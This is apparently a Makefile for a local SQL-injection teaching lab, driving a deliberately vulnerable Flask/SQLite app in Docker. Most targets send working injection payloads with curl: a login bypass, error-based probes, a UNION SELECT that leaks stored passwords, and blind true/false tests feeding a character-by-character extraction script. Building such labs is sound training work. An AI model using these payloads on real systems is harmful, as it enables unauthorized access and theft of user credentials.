SHELL := /bin/bash
COMPOSE ?= docker compose
BASE ?= http://127.0.0.1:8085

.DEFAULT_GOAL := help

.PHONY: help up down reset logs ps shell sql index normal badpw bypass error error-table union search blind-true blind-false blind-extract test

help: ## Show this help
	@grep -E '^[a-zA-Z0-9_-]+:.*?## ' $(MAKEFILE_LIST) | awk 'BEGIN {FS = ":.*?## "}; {printf "  %-15s %s\n", $$1, $$2}'

up: ## Build and start the vulnerable app
	$(COMPOSE) up -d --build

down: ## Stop and remove the container
	$(COMPOSE) down

reset: down up ## Recreate the container (fresh database)

logs: ## Follow the app log (Flask + SQL queries)
	$(COMPOSE) logs -f

ps: ## Show container status
	$(COMPOSE) ps

shell: ## Open a shell in the container
	$(COMPOSE) exec web bash

sql: ## Show the last SQL queries from the log
	$(COMPOSE) logs --tail=40 web | grep -E '\[SQL\]|\[DB\]' || true

index: ## Fetch the menu page
	curl -s "$(BASE)/"

normal: ## Log in with the valid credentials
	curl -s -X POST --data-urlencode "username=alice" --data-urlencode "password=wonderland" "$(BASE)/login"

badpw: ## Log in with a wrong password
	curl -s -X POST --data-urlencode "username=alice" --data-urlencode "password=nope" "$(BASE)/login"

bypass: ## Authentication bypass with ' OR 1=1 -- 
	curl -s -X POST --data-urlencode "username=' OR 1=1 -- " --data-urlencode "password=x" "$(BASE)/login"

error: ## Trigger a visible SQLite syntax error
	curl -s -X POST --data-urlencode "username='" --data-urlencode "password=x" "$(BASE)/login"

error-table: ## Trigger a "no such table" SQLite error
	curl -s -X POST --data-urlencode "username=' AND (SELECT 1 FROM nope) -- " --data-urlencode "password=x" "$(BASE)/login"

union: ## UNION SELECT: leak the password in the role column
	curl -s -X POST --data-urlencode "username=' UNION SELECT id, username, password FROM users -- " --data-urlencode "password=x" "$(BASE)/login"

search: ## Normal (non-injecting) search
	curl -s -G --data-urlencode "q=flag" "$(BASE)/search"

blind-true: ## Blind SQLi: always true
	curl -s -G --data-urlencode "q=' OR 1=1 -- " "$(BASE)/search"

blind-false: ## Blind SQLi: always false
	curl -s -G --data-urlencode "q=' AND 1=2 -- " "$(BASE)/search"

blind-extract: ## Extract the secret character by character
	BASE="$(BASE)" python3 extract.py

test: ## Run the whole demo sequence
	@echo '=== normal login ==='; $(MAKE) normal
	@echo; echo '=== wrong password ==='; $(MAKE) badpw
	@echo; echo '=== auth bypass ==='; $(MAKE) bypass
	@echo; echo '=== SQL error ==='; $(MAKE) error
	@echo; echo '=== UNION leak ==='; $(MAKE) union
	@echo; echo '=== search ==='; $(MAKE) search
	@echo; echo '=== blind true ==='; $(MAKE) blind-true
	@echo; echo '=== blind false ==='; $(MAKE) blind-false
	@echo; echo '=== blind extraction ==='; $(MAKE) blind-extract
